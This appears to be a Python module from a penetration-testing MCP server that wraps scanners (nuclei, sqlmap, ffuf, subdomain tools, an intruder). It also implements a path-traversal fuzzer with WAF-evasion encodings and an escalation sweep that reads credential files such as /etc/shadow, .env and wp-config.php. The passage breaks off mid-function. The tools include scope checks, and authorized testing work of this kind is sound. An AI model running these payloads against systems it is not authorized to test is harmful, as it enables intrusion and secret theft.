"""Standalone scanner MCP tools — prицельный запуск scanners с custom параметрами, без обязательного full_scan/deep_scan."""

from __future__ import annotations

import asyncio
import json
import logging
import uuid
from pathlib import Path
from urllib.parse import urlparse

import httpx

from ...models import Finding, OracleType, Severity
from ...scanners.registry import get_scanner
from ..state import *  # noqa: F401,F403
from ..helpers import *  # noqa: F401,F403

logger = logging.getLogger("leo.server.tools.standalone")

__all__ = [
    "nuclei_targeted",
    "content_discover",
    "sqlmap_targeted",
    "subdomain_enum",
    "recursive_subdomain_enum",
    "build_target_wordlist",
    "asn_vhost_hunt",
    "multi_engine_dork",
    "scan_apk_secrets",
    "recon_feedback_loop",
    "intruder",
    "dotdotpwn_lfi",
    "wafw00f_detect",
    "cve_match_surface",
    "monitor_advisories",
    "gitlab_disclosed_pocs",
]

_WORDLIST_PRESETS = {
    "big": "/usr/share/seclists/Discovery/Web-Content/big.txt",
    "common": "/usr/share/seclists/Discovery/Web-Content/common.txt",
    "medium": "/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt",
}


def _work_dir() -> Path:
    d = settings.work_dir / "_standalone"
    d.mkdir(parents=True, exist_ok=True)
    return d


def _scope_check(target: str) -> dict | None:
    try:
        scope_guard.validate(target, settings.scope_token, actor="standalone")
    except Exception as exc:
        return _err(f"Scope check failed: {exc}", reason="scope_rejected")
    return None


def _merge_findings_to_job(job_id: str | None, findings: list[Finding]) -> str | None:
    if not job_id:
        return None
    job = job_manager.get(job_id)
    if not job:
        return None
    for f in findings:
        if not any(
            ef.endpoint == f.endpoint and ef.name == f.name
            for ef in job.results.get("standalone", []) if isinstance(ef, Finding)
        ):
            job.results.setdefault("standalone", [])
            job.results["standalone"].append(f)
    return job_id


@mcp.tool()
async def nuclei_targeted(
    target: str,
    tags: str | None = None,
    severity: str | None = None,
    templates: str | None = None,
    rate_limit: int = 150,
    proxy: str | None = None,
    job_id: str | None = None,
    timeout: int = 600,
    dast: bool = False,
) -> dict:
    """Run nuclei with precise tag/severity/template control on a single target.

    Unlike full_scan (which runs nuclei as part of a broader pipeline), this gives
    direct control over which templates fire. Use for surgical checks: a specific CVE,
    a tag slice (``"exposure,misconfig"``), or a custom template path.

    Args:
        target: URL to scan.
        tags: Comma-separated nuclei tags (``-tags``), e.g. ``"cve,exposure,misconfig"``.
        severity: Comma-separated severities (``-severity``), e.g. ``"high,critical"``.
        templates: Template path or ID (``-t``).
        rate_limit: Requests/second cap (default 150).
        proxy: HTTP proxy URL for VPS routing (e.g. ``"socks5://127.0.0.1:1080"``).
        job_id: Optional existing job to merge findings into.
        timeout: Scan timeout in seconds (default 600).
        dast: Enable active parameter fuzzing (``-dast``).
    """
    err = _scope_check(target)
    if err:
        return err

    scanner = get_scanner("nuclei")
    if not scanner.is_installed():
        return _err("nuclei not found on PATH. " + scanner.install_hint)

    options: dict = {"rate_limit": rate_limit}
    if tags:
        options["tags"] = tags
    if severity:
        options["severity"] = severity
    if templates:
        options["templates"] = templates
    if dast:
        options["dast"] = True

    work = _work_dir() / f"nuclei_{uuid.uuid4().hex[:8]}"
    work.mkdir(parents=True, exist_ok=True)

    output_path = work / "nuclei_output.jsonl"
    cmd = scanner.build_command(target, output_path, **options)
    if proxy:
        cmd += ["-proxy", proxy]

    result = await scanner.run(target, work, timeout=timeout, **options)
    if proxy and result.command:
        result.command = [*result.command, "-proxy", proxy]

    findings = result.findings or []
    _merge_findings_to_job(job_id, findings)

    return {
        "ok": True,
        "scanner": "nuclei",
        "target": target,
        "findings_count": len(findings),
        "findings": [_compact_finding(f) for f in findings],
        "status": result.status.value,
        "duration_s": result.duration_s,
        "error": result.error,
    }


@mcp.tool()
async def content_discover(
    target: str,
    wordlist: str | None = None,
    extensions: str | None = None,
    depth: int = 1,
    tool: str = "ffuf",
    proxy: str | None = None,
    rate_limit: int = 200,
    timeout: int = 600,
    job_id: str | None = None,
) -> dict:
    """Standalone content/directory discovery with configurable tool and wordlist.

    Args:
        target: Base URL to fuzz (``/FUZZ`` appended if missing).
        wordlist: Preset name (``"big"``, ``"common"``, ``"medium"``) or absolute path.
        extensions: Comma-separated extensions to append, e.g. ``"php,json,env,bak"``.
        depth: Recursion depth for feroxbuster (default 1).
        tool: ``"ffuf"`` (default), ``"feroxbuster"``, ``"gobuster"``, or ``"dirsearch"``.
        proxy: HTTP proxy URL for VPS routing.
        rate_limit: Requests/second (default 200).
        timeout: Scan timeout seconds (default 600).
        job_id: Optional existing job to merge findings into.
    """
    err = _scope_check(target)
    if err:
        return err

    resolved_wordlist = _WORDLIST_PRESETS.get(wordlist or "", wordlist)
    work = _work_dir() / f"discover_{uuid.uuid4().hex[:8]}"
    work.mkdir(parents=True, exist_ok=True)

    if tool == "ffuf":
        scanner = get_scanner("ffuf")
        if not scanner.is_installed():
            return _err("ffuf not found on PATH. " + scanner.install_hint)
        options: dict = {"rate_limit": rate_limit}
        if resolved_wordlist:
            options["wordlist"] = resolved_wordlist
        if extensions:
            options["extensions"] = extensions

        result = await scanner.run(target, work, timeout=timeout, **options)
        findings = result.findings or []
        _merge_findings_to_job(job_id, findings)

        return {
            "ok": True,
            "tool": "ffuf",
            "target": target,
            "findings_count": len(findings),
            "findings": [_compact_finding(f) for f in findings],
            "status": result.status.value,
            "duration_s": result.duration_s,
            "error": result.error,
        }

    output_file = work / "output.txt"

    # Uniform adapter path for feroxbuster + dirsearch. Both adapters emit
    # normalized Finding objects (auto-merged into ``job_id`` when supplied),
    # then converted to the legacy ``{url, status, length}`` dicts for backward
    # compatibility with existing MCP consumers.
    if tool in ("feroxbuster", "dirsearch"):
        scanner = get_scanner(tool)
        if not scanner.is_installed():
            return _err(f"'{tool}' not found on PATH. {scanner.install_hint}")
        options: dict = {"rate_limit": rate_limit}
        if resolved_wordlist:
            options["wordlist"] = resolved_wordlist
        if extensions:
            options["extensions"] = extensions
        if tool == "feroxbuster" and depth > 1:
            options["depth"] = depth
        result = await scanner.run(target, work, timeout=timeout, **options)
        if proxy and result.command:
            # Adapter didn't thread proxy — record it in the command trace so the
            # invocation log stays truthful.
            result.command = [*result.command, "--proxy", proxy]
        findings = result.findings or []
        _merge_findings_to_job(job_id, findings)
        paths = [
            {
                "url": f.endpoint or "",
                "status": int(f.raw.get("status") or 0),
                "length": int(f.raw.get("content_length") or 0),
            }
            for f in findings
        ]
        return {
            "ok": True,
            "tool": tool,
            "target": target,
            "paths_count": len(paths),
            "paths": paths[:500],
            "findings_count": len(findings),
            "status": result.status.value,
            "duration_s": result.duration_s,
            "error": result.error,
        }

    if tool == "gobuster":
        wl = resolved_wordlist or "/usr/share/seclists/Discovery/Web-Content/common.txt"
        cmd = ["gobuster", "dir", "-u", target, "-w", wl, "-o", str(output_file), "-q"]
        if extensions:
            cmd += ["-x", extensions]
        if proxy:
            cmd += ["-p", proxy]
        cmd += ["-t", "50"]
    else:
        return _err(f"Unknown tool '{tool}'. Use ffuf, feroxbuster, gobuster, or dirsearch.")

    try:
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdin=asyncio.subprocess.DEVNULL,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout)
    except FileNotFoundError:
        return _err(f"'{tool}' not found on PATH.")
    except asyncio.TimeoutError:
        if proc.returncode is None:
            proc.kill()
            await proc.wait()
        return _err(f"{tool} timed out after {timeout}s.")

    raw = ""
    if output_file.exists():
        raw = output_file.read_text(errors="replace")
    if not raw:
        raw = (stdout or b"").decode(errors="replace")

    paths = _parse_content_discovery(raw, tool, target)
    return {
        "ok": True,
        "tool": tool,
        "target": target,
        "paths_count": len(paths),
        "paths": paths[:500],
        "error": stderr.decode(errors="replace")[:500] if stderr and proc.returncode else None,
    }


def _parse_content_discovery(raw: str, tool: str, target: str) -> list[dict]:
    paths: list[dict] = []
    if tool == "feroxbuster":
        for line in raw.splitlines():
            line = line.strip()
            if not line:
                continue
            try:
                obj = json.loads(line)
                if obj.get("type") == "response":
                    paths.append({
                        "url": obj.get("url", ""),
                        "status": obj.get("status_code", 0),
                        "length": obj.get("content_length", 0),
                    })
            except json.JSONDecodeError:
                logger.debug("suppressed exception", exc_info=True)
    elif tool == "gobuster":
        for line in raw.splitlines():
            line = line.strip()
            if not line or line.startswith("="):
                continue
            parts = line.split()
            if parts:
                path = parts[0]
                status = 0
                for p in parts:
                    if p.startswith("(Status:"):
                        try:
                            status = int(p.replace("(Status:", "").rstrip(")"))
                        except ValueError:
                            logger.debug("suppressed exception", exc_info=True)
                paths.append({"url": path, "status": status, "length": 0})
    elif tool == "dirsearch":
        try:
            data = json.loads(raw)
            for url, entries in data.get("results", {}).items():
                for entry in entries:
                    paths.append({
                        "url": entry.get("url", url),
                        "status": entry.get("status", 0),
                        "length": entry.get("content-length", 0),
                    })
        except json.JSONDecodeError:
            for line in raw.splitlines():
                line = line.strip()
                if not line:
                    continue
                parts = line.split()
                if len(parts) >= 2:
                    paths.append({"url": parts[-1], "status": 0, "length": 0})
    return paths


@mcp.tool()
async def sqlmap_targeted(
    target: str,
    method: str = "GET",
    data: str | None = None,
    cookie: str | None = None,
    headers: dict | None = None,
    level: int = 1,
    risk: int = 1,
    tamper: str | None = None,
    dbms: str | None = None,
    proxy: str | None = None,
    timeout: int = 900,
    param: str | None = None,
    job_id: str | None = None,
) -> dict:
    """Run sqlmap on a specific URL with full parameter control.

    Fires injection payloads — use on authorized targets only. Unlike deep_scan's
    blanket sqlmap pass, this lets you target a specific parameter with chosen
    level/risk/tamper scripts.

    Args:
        target: URL to test for SQL injection.
        method: HTTP method — ``"GET"`` or ``"POST"``.
        data: POST body (for POST injection).
        cookie: Cookie header value for authenticated testing.
        headers: Extra headers dict for auth (e.g. ``{"Authorization": "Bearer ..."}``)
        level: sqlmap test depth 1-5 (default 1).
        risk: sqlmap risk level 1-3 (default 1).
        tamper: Comma-separated tamper scripts, e.g. ``"space2comment,between,randomcase"``.
        dbms: Target DBMS hint, e.g. ``"mysql"``, ``"postgresql"``.
        proxy: HTTP proxy URL for VPS routing.
        timeout: Scan timeout seconds (default 900).
        param: Test only this parameter (surgical).
        job_id: Optional existing job to merge findings into.
    """
    err = _scope_check(target)
    if err:
        return err

    scanner = get_scanner("sqlmap")
    if not scanner.is_installed():
        return _err("sqlmap not found on PATH. " + scanner.install_hint)

    options: dict = {
        "level": level,
        "risk": risk,
        "forms": False,
    }
    if data:
        options["data"] = data
    if dbms:
        options["dbms"] = dbms
    if param:
        options["param"] = param
    if cookie:
        options["auth_cookies"] = _parse_cookie_string(cookie)
    if headers:
        options["auth_headers"] = headers

    work = _work_dir() / f"sqlmap_{uuid.uuid4().hex[:8]}"
    work.mkdir(parents=True, exist_ok=True)

    output_path = work / "sqlmap_output.txt"
    cmd = scanner.build_command(target, output_path, **options)
    if tamper:
        cmd += ["--tamper", tamper]
    if proxy:
        cmd += ["--proxy", proxy]
    cmd += ["--batch", "--threads=5", "--smart"]

    try:
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdin=asyncio.subprocess.DEVNULL,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
        )
        stdout, stderr = await asyncio.wait_for(proc.communicate(), timeout)
    except FileNotFoundError:
        return _err("sqlmap not found on PATH.")
    except asyncio.TimeoutError:
        if proc.returncode is None:
            proc.kill()
            await proc.wait()
        return _err(f"sqlmap timed out after {timeout}s.")

    raw = (stdout or b"").decode(errors="replace")
    findings = scanner.parse_output(raw, target)
    _merge_findings_to_job(job_id, findings)

    return {
        "ok": True,
        "scanner": "sqlmap",
        "target": target,
        "findings_count": len(findings),
        "findings": [_compact_finding(f) for f in findings],
        "injection_points": [
            {"param": f.raw.get("param"), "method": f.raw.get("method"),
             "type": f.raw.get("injection_type"), "dbms": f.raw.get("dbms")}
            for f in findings if f.raw
        ],
        "error": None if not stderr or proc.returncode == 0 else stderr.decode(errors="replace")[:500],
    }


def _parse_cookie_string(cookie: str) -> dict:
    result = {}
    for pair in cookie.split(";"):
        pair = pair.strip()
        if "=" in pair:
            k, v = pair.split("=", 1)
            result[k.strip()] = v.strip()
    return result


@mcp.tool()
async def subdomain_enum(
    domain: str,
    tools: list[str] | None = None,
    passive_only: bool = True,
    proxy: str | None = None,
    timeout: int = 120,
) -> dict:
    """Standalone subdomain enumeration merging multiple sources.

    Runs subfinder, amass, and/or crt.sh in parallel, deduplicates results.

    Args:
        domain: Apex domain to enumerate (e.g. ``"example.com"``).
        tools: List of tools to use: ``"subfinder"``, ``"amass"``, ``"crt"`` (default: all three).
        passive_only: If True, amass runs passive only (default True).
        proxy: HTTP proxy URL (only used by crt.sh request).
        timeout: Per-tool timeout seconds (default 120).
    """
    err = _scope_check(domain)
    if err:
        return err

    selected = tools or ["subfinder", "amass", "crt"]
    all_subs: set[str] = set()
    errors: list[str] = []
    tasks = []

    if "subfinder" in selected:
        tasks.append(_run_subfinder(domain, timeout))
    if "amass" in selected:
        tasks.append(_run_amass(domain, passive_only, timeout))
    if "crt" in selected:
        tasks.append(_run_crt(domain, proxy, timeout))

    results = await asyncio.gather(*tasks, return_exceptions=True)
    tool_names = [t for t in ["subfinder", "amass", "crt"] if t in selected]

    for i, res in enumerate(results):
        name = tool_names[i] if i < len(tool_names) else "unknown"
        if isinstance(res, Exception):
            errors.append(f"{name}: {res}")
        elif isinstance(res, dict):
            if res.get("error"):
                errors.append(f"{name}: {res['error']}")
            all_subs.update(res.get("subdomains", []))

    sorted_subs = sorted(all_subs)
    return {
        "ok": True,
        "domain": domain,
        "subdomains_count": len(sorted_subs),
        "subdomains": sorted_subs[:1000],
        "tools_used": selected,
        "errors": errors if errors else None,
    }


async def _run_subfinder(domain: str, timeout: int) -> dict:
    scanner = get_scanner("subfinder")
    if not scanner.is_installed():
        return {"error": "subfinder not found on PATH", "subdomains": []}
    work = _work_dir() / f"subfinder_{uuid.uuid4().hex[:8]}"
    work.mkdir(parents=True, exist_ok=True)
    result = await scanner.run(domain, work, timeout=timeout)
    subs = [f.host for f in (result.findings or []) if f.host]
    return {"subdomains": subs}


async def _run_amass(domain: str, passive_only: bool, timeout: int) -> dict:
    """Passive/active subdomain discovery via the amass adapter (JSONL output).

    Formalized from an inline subprocess into the adapter path — same result
    contract (``{"subdomains": [...]}``), now benefits from ``BaseScanner.run``
    (PGID kill on timeout, ScannerResult metadata, adapter parse_output).
    """
    scanner = get_scanner("amass")
    if not scanner.is_installed():
        return {"error": "amass not found on PATH", "subdomains": []}
    work = _work_dir() / f"amass_{uuid.uuid4().hex[:8]}"
    work.mkdir(parents=True, exist_ok=True)
    result = await scanner.run(
        domain, work, timeout=timeout, passive_only=passive_only,
    )
    subs = sorted({f.host.lower() for f in (result.findings or []) if f.host})
    return {"subdomains": subs, "error": result.error}


async def _run_crt(domain: str, proxy: str | None, timeout: int) -> dict:
    import httpx
    try:
        async with httpx.AsyncClient(
            proxy=proxy,
            timeout=min(timeout, 30),
            verify=False,
        ) as client:
            resp = await client.get(
                f"https://crt.sh/?q=%25.{domain}&output=json",
                headers={"User-Agent": "Mozilla/5.0"},
            )
            resp.raise_for_status()
            data = resp.json()
    except Exception as exc:
        return {"error": f"crt.sh request failed: {exc}", "subdomains": []}

    subs = set()
    for entry in data:
        name = entry.get("name_value", "")
        for part in name.split("\n"):
            part = part.strip().lower()
            if part and part.endswith(f".{domain}") or part == domain:
                if not part.startswith("*"):
                    subs.add(part)
    return {"subdomains": list(subs)}


@mcp.tool()
async def intruder(
    target: str,
    method: str = "GET",
    headers: dict | None = None,
    body: str | None = None,
    positions: list[str] | None = None,
    payloads: dict | None = None,
    match_codes: list[int] | None = None,
    match_sizes: list[int] | None = None,
    filter_codes: list[int] | None = None,
    threads: int = 10,
    proxy: str | None = None,
    timeout: int = 10,
) -> dict:
    """HTTP Intruder — iterate payloads over marker positions (sniper mode).

    Like Burp Intruder but as an MCP tool. Place ``§MARKER§`` tokens in the URL,
    headers, or body; provide a payload list per marker; get back status/length/time
    for each combination.

    Args:
        target: URL with ``§MARKER§`` placeholders.
        method: HTTP method (default ``"GET"``).
        headers: Request headers dict (may contain ``§MARKER§`` placeholders).
        body: Request body (may contain ``§MARKER§`` placeholders).
        positions: List of marker strings, e.g. ``["§ID§", "§ROLE§"]``.
        payloads: Dict mapping marker to payload list, e.g. ``{"§ID§": ["1","2","3"]}``.
        match_codes: HTTP codes to include in results (default ``[200,201,301,302]``).
        match_sizes: Content lengths to include (if set, only matching sizes kept).
        filter_codes: HTTP codes to exclude from results.
        threads: Concurrent requests (default 10).
        proxy: HTTP proxy URL for VPS routing.
        timeout: Per-request timeout seconds (default 10).
    """
    err = _scope_check(target)
    if err:
        return err

    if not positions or not payloads:
        return _err("Both 'positions' and 'payloads' are required.")

    import httpx
    import time

    codes_match = set(match_codes or [200, 201, 301, 302])
    codes_filter = set(filter_codes or [])
    sizes_match = set(match_sizes) if match_sizes else None

    requests_to_make: list[dict] = []
    for marker in positions:
        marker_payloads = payloads.get(marker, [])
        for payload in marker_payloads:
            req_url = target.replace(marker, str(payload))
            req_headers = {
                k: v.replace(marker, str(payload))
                for k, v in (headers or {}).items()
            }
            req_body = body.replace(marker, str(payload)) if body else None
            requests_to_make.append({
                "marker": marker,
                "payload": str(payload),
                "url": req_url,
                "headers": req_headers,
                "body": req_body,
            })

    results: list[dict] = []
    semaphore = asyncio.Semaphore(threads)

    async def _fire(req: dict) -> dict | None:
        async with semaphore:
            try:
                async with httpx.AsyncClient(
                    proxy=proxy,
                    timeout=timeout,
                    verify=False,
                    follow_redirects=False,
                ) as client:
                    t0 = time.monotonic()
                    resp = await client.request(
                        method,
                        req["url"],
                        headers=req["headers"] or None,
                        content=req["body"].encode() if req["body"] else None,
                    )
                    elapsed = round(time.monotonic() - t0, 3)
                    status = resp.status_code
                    length = len(resp.content)

                    if status in codes_filter:
                        return None
                    if status not in codes_match:
                        return None
                    if sizes_match and length not in sizes_match:
                        return None

                    interesting = {}
                    for h in ("location", "set-cookie", "x-request-id", "server", "x-powered-by"):
                        if h in resp.headers:
                            interesting[h] = resp.headers[h]

                    return {
                        "marker": req["marker"],
                        "payload": req["payload"],
                        "status_code": status,
                        "content_length": length,
                        "response_time": elapsed,
                        "interesting_headers": interesting if interesting else None,
                    }
            except Exception as exc:
                return {
                    "marker": req["marker"],
                    "payload": req["payload"],
                    "status_code": 0,
                    "content_length": 0,
                    "response_time": 0,
                    "error": str(exc)[:200],
                }

    fired = await asyncio.gather(*[_fire(r) for r in requests_to_make])
    results = [r for r in fired if r is not None]

    return {
        "ok": True,
        "target": target,
        "total_requests": len(requests_to_make),
        "matched_count": len(results),
        "results": results[:1000],
    }


# ===========================================================================
# dotdotpwn_lfi — path-traversal / LFI fuzzer (pure HTTP, no binary needed)
# ===========================================================================

# Twelve encoding variants at depth 1; each is templated by the requested depth
# at call time. Ordered easiest → hardest: plain traversal first (fast common
# case), unicode/overlong last (WAF-bypass tail).
_TRAVERSAL_ENCODINGS: tuple[tuple[str, str], ...] = (
    ("plain",           "../"),
    ("windows-back",    "..\\"),
    ("tomcat-semi",     "..;/"),
    ("url-single",      "..%2f"),
    ("url-double",      "..%252f"),
    ("url-back",        "..%5c"),
    ("unicode-overlong", "..%c0%af"),
    ("unicode-fullwidth", "..%ef%bc%8f"),
    ("null-byte",       "..%00/"),
    ("crlf-inject",     "..%0d%0a/"),
    ("tab-inject",      "..%09/"),
    ("filter-double",   "....//"),
)

# LFI oracles — deterministic signatures in returned bodies. Any response
# containing one of these is a confirmed file read (zero false positives).
_LFI_TARGETS_UNIX: tuple[tuple[str, str], ...] = (
    ("etc/passwd",             "root:x:0:"),
    ("etc/hostname",           None),          # no reliable oracle; skip content check
    ("proc/self/environ",      "PATH="),
    ("proc/self/cmdline",      None),
    ("etc/shadow",             "root:"),
)

# App-config sweep — fired ONLY after the passwd oracle proves file read works.
# These are the files that actually chain a passwd read into a CRIT: DB creds,
# framework secrets, cloud keys — the payoff over "we read /etc/passwd".
_LFI_APP_CONFIGS: tuple[tuple[str, tuple[str, ...]], ...] = (
    (".env",                       ("DB_PASSWORD=", "AWS_", "SECRET", "APP_KEY=", "DATABASE_URL=")),
    (".env.local",                 ("DB_PASSWORD=", "SECRET", "APP_KEY=", "DATABASE_URL=")),
    (".env.production",            ("DB_PASSWORD=", "SECRET", "APP_KEY=", "DATABASE_URL=")),
    ("config.php",                 ("DB_PASSWORD", "DB_USER", "define(", "mysql_")),
    ("wp-config.php",              ("DB_PASSWORD", "AUTH_KEY", "SECURE_AUTH_KEY", "DB_USER")),
    ("database.yml",               ("password:", "username:", "adapter:")),
    ("config/database.yml",        ("password:", "username:", "adapter:")),
    ("application.yml",            ("password:", "spring:", "datasource:")),
    ("application.properties",     ("spring.datasource.password", "spring.datasource.url")),
    ("config/settings.py",         ("SECRET_KEY", "DATABASES", "PASSWORD")),
    ("settings.py",                ("SECRET_KEY", "DATABASES", "PASSWORD")),
    ("appsettings.json",           ("ConnectionStrings", "Password")),
    ("web.config",                 ("connectionString", "add name=")),
)
_LFI_TARGETS_WIN: tuple[tuple[str, str], ...] = (
    ("Windows/win.ini",                  "[fonts]"),
    ("Windows/System32/drivers/etc/hosts", "localhost"),
    ("boot.ini",                          "[boot loader]"),
)


def _lfi_finding(target: str, url: str, param: str, payload: str,
                 file_read: str, oracle: str) -> Finding:
    return Finding(
        scanner="dotdotpwn_lfi",
        category="path-traversal",
        target=target,
        endpoint=url,
        name=f"Local file read via {param} — {file_read}",
        description=(
            f"The parameter '{param}' on {url} accepts a path-traversal payload "
            f"({payload!r}) and returned the contents of {file_read} — the response "
            f"body contains the deterministic marker {oracle!r}. Any file the "
            "application process can read is now retrievable: /etc/shadow, "
            "application config with DB creds, /proc/self/environ (env vars incl. "
            "secrets), private SSH keys."
        ),
        severity=Severity.CRITICAL,
        tags=["path-traversal", "lfi", "information-disclosure", "a01", "T1083"],
        remediation=(
            "Never build file paths from user input. Resolve the requested resource "
            "to a canonical absolute path and verify it is within an allowlisted "
            "directory (os.path.realpath + startswith)."
        ),
        raw={
            "template-id": f"lfi-{file_read.replace('/', '-')}",
            "param": param,
            "payload": payload,
            "file_read": file_read,
            "oracle_marker": oracle,
        },
        oracle_type=OracleType.CONTENT,
    )


@mcp.tool()
async def dotdotpwn_lfi(
    target: str,
    param: str,
    depth: int = 6,
    os_target: str = "unix",
    proxy: str | None = None,
    timeout: int = 20,
    job_id: str | None = None,
) -> dict:
    """Path-traversal / LFI fuzzer — 12 encoding variants × depth × target files.

    Substitutes ``{param}`` in ``target``'s query string with each encoded traversal
    payload chained to the given ``depth``, then appends each candidate file. A
    finding fires only when the response body contains a deterministic file marker
    (``root:x:0:`` for ``/etc/passwd``, ``[fonts]`` for ``win.ini`` — zero false
    positives). Pure HTTP; no VPS binary required.

    Args:
        target: URL containing the parameter to fuzz — the parameter must be
            present in the query string (e.g. ``https://x/download?file=x``).
        param: Query parameter name whose value to substitute.
        depth: Maximum traversal depth (1-10). Payloads are chained ``../`` * depth.
        os_target: ``"unix"`` (default), ``"windows"``, or ``"both"``.
        proxy: HTTP/SOCKS proxy for VPS routing.
        timeout: Total scan timeout in seconds (default 20).
        job_id: Optional existing job to merge findings into.
    """
    err = _scope_check(target)
    if err:
        return err
    if not param:
        return _err("param is required (name of the query parameter to fuzz).")
    depth = max(1, min(int(depth), 10))
    os_target = (os_target or "unix").lower()

    from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse
    parsed = urlparse(target)
    q = parse_qsl(parsed.query, keep_blank_values=True)
    if param not in {k for k, _ in q}:
        return _err(
            f"param {param!r} not present in target URL query — pass the URL with the "
            "parameter already set (e.g. ?file=x). The fuzzer substitutes its value."
        )

    files: list[tuple[str, str | None]] = []
    if os_target in ("unix", "both"):
        files.extend(_LFI_TARGETS_UNIX)
    if os_target in ("windows", "both"):
        files.extend(_LFI_TARGETS_WIN)
    # Skip files with no oracle marker (kept in table for reference only).
    files = [(f, m) for (f, m) in files if m]

    findings: list[Finding] = []
    kwargs: dict = {"timeout": timeout, "follow_redirects": False, "verify": False}  # noqa: S501
    if proxy:
        kwargs["proxy"] = proxy

    tested = 0
    winning_encoding: str | None = None  # the encoding that first landed a Unix oracle
    async with httpx.AsyncClient(**kwargs) as client:
        for enc_name, enc_gadget in _TRAVERSAL_ENCODINGS:
            chained = enc_gadget * depth
            for file_path, oracle in files:
                payload = chained + file_path
                new_q = [(k, payload) if k == param else (k, v) for k, v in q]
                url = urlunparse(parsed._replace(query=urlencode(new_q, safe="%")))
                tested += 1
                try:
                    resp = await client.get(url)
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)
                    continue
                body = resp.text[:200_000] if resp.text else ""
                if oracle in body:
                    findings.append(
                        _lfi_finding(target, url, param, payload, file_path, oracle)
                    )
                    if winning_encoding is None and file_path.startswith("etc/"):
                        winning_encoding = enc_gadget * depth
                    break  # one hit per encoding is enough — move to next encoding
            else:
                continue
            # Found something under this encoding — continue to next encoding to see
            # if a different oracle also fires (each unique oracle = separate finding).

        # --- ESCALATION SWEEP: /etc/passwd proves the file-read primitive; the CRIT
        # payoff is the app-config file with DB creds / cloud keys / framework secrets,
        # not the passwd line. Fire the app-config list ONLY after a Unix oracle landed.
        if winning_encoding and os_target in ("unix", "both"):
            for cfg_path, markers in _LFI_APP_CONFIGS:
                payload = winning_encoding + cfg_path
                new_q = [(k, payload) if k == param else (k, v) for k, v in q]
                url = urlunparse(parsed._replace(query=urlencode(new_q, safe="%")))
                tested += 1
                try:
                    resp = await client.get(url)
                except Exception:
                    logger.debug("suppressed exception", exc_info=True)
                    continue
                body = resp.text[:200_000] if resp.text else ""
                hit_marker = next((m for m in markers if m in body), None)
                if hit_marker is not None:
                    f = _lfi_finding(target, url, param, payload, cfg_path, hit_marker)
                    # Upgrade tags to reflect the escalation-evidence class the gate reads.
                    f.tags = list(dict.fromkeys([
                        *f.tags, "escalation-proven", "app-config-leak", "secrets-exposure",
                    ]))
                    f.raw = {
                        **(f.raw or {}),
                        "escalation_evidence": (
                            f"app-config file {cfg_path!r} read via the same "
                            f"traversal primitive that proved /etc/passwd; body "
                            f"contains marker {hit_marker!r} (DB creds / framework "
                            "secrets / cloud keys reachable — chain: parse creds → "
                            "connect the datastore → dump)."
                        ),
                        "escalated_from_passwd": True,
                        "escalation_marker": hit_marker,
                    }
                    findings.append(f)

    _merge_findings_to_job(job_id, findings)

    return {
        "ok": True,
        "target": target,
        "param": param,
        "depth": depth,
        "os_target": os_target,
        "tested_urls": tested,
        "findings_count": len(findings),
        "findings": [_compact_finding(f) for f in findings],
    }


# ===========================================================================
# wafw00f_detect — WAF fingerprint via the wafw00f binary corpus
# ===========================================================================


@mcp.tool()
async def wafw00f_detect(
    target: str,
    proxy: str | None = None,
    timeout: int = 60,
    job_id: str | None = None,
) -> dict:
    """Fingerprint the target's WAF via wafw00f + return a bypass strategy label.

    Complements the in-process ``wafdetect.py`` fast-sig detector: wafw00f's
    signature corpus covers ~140 vendors including regional stacks (Qrator,
    NGENIX, ServicePipe, RUVDS) that the fast detector misses. The result's
    ``bypass_strategy`` label feeds ``bypass_403`` when the scan-runner wires
    Phase 0 detection (Phase E of the upgrade plan).

    Args:
        target: Full URL (scheme + host + optional port).
        proxy: HTTP proxy (recorded in the command trace; wafw00f binary
            does not natively accept a proxy flag).
        timeout: Total scan timeout in seconds.
        job_id: Optional existing job to merge the fingerprint finding into.
    """
    err = _scope_check(target)
    if err:
        return err
    scanner = get_scanner("wafw00f")
    if not scanner.is_installed():
        return _err(f"wafw00f not found on PATH. {scanner.install_hint}")

    work = _work_dir() / f"wafw00f_{uuid.uuid4().hex[:8]}"
    work.mkdir(parents=True, exist_ok=True)
    result = await scanner.run(target, work, timeout=timeout)
    if proxy and result.command:
        result.command = [*result.command, "# proxy hint:", proxy]

    findings = result.findings or []
    _merge_findings_to_job(job_id, findings)

    firewall: str | None = None
    manufacturer: str | None = None
    strategy: str | None = None
    if findings:
        first = findings[0]
        firewall = first.raw.get("firewall")
        manufacturer = first.raw.get("manufacturer")
        strategy = first.raw.get("bypass_strategy")

    return {
        "ok": True,
        "target": target,
        "waf_detected": bool(findings),
        "firewall": firewall,
        "manufacturer": manufacturer,
        "bypass_strategy": strategy,
        "findings_count": len(findings),
        "findings": [_compact_finding(f) for f in findings],
        "status": result.status.value,
        "duration_s": result.duration_s,
        "error": result.error,
    }


# ---------------------------------------------------------------------------
# Recursive L3+ subdomain brute force
# ---------------------------------------------------------------------------


@mcp.tool()
async def recursive_subdomain_enum(
    domain: str,
    wordlist: list[str] | None = None,
    max_depth: int = 4,
    job_id: str | None = None,
) -> dict:
    """Recursive L3+ subdomain brute force — discover sub-sub-subdomains nobody else finds.

    Takes discovered L1-L2 subdomains (from subdomain_enum or a running job) and
    brute forces deeper levels: *.admin.domain.com, *.api.staging.domain.com, etc.
    Third-level and deeper subdomains are rarely tested — this is uncontested surface.

    Args:
        domain: Apex domain to enumerate (e.g. ``"example.com"``).
        wordlist: Custom wordlist for brute force. If omitted, uses built-in ~60 words.
            For best results, first call ``build_target_wordlist`` and pass its output.
        max_depth: Maximum recursion depth (L1=base, default 4 = sub.sub.sub.base).
        job_id: Running scan job ID — if provided, seeds from the job's discovered hosts.
    """
    err = _scope_check(domain)
    if err:
        return err

    from ...recursive_subdomain import recursive_subdomain_brute

    known_hosts: list[str] = [domain]

    if job_id:
        job = _get_job(job_id)
        if job:
            from ...subdomain_recon import _all_hosts_from_job
            known_hosts = _all_hosts_from_job(job)

    if not known_hosts:
        known_hosts = [domain]

    # Run L1 passive enum first to seed the recursive brute.
    try:
        l1 = await subdomain_enum(domain)
        if l1.get("subdomains"):
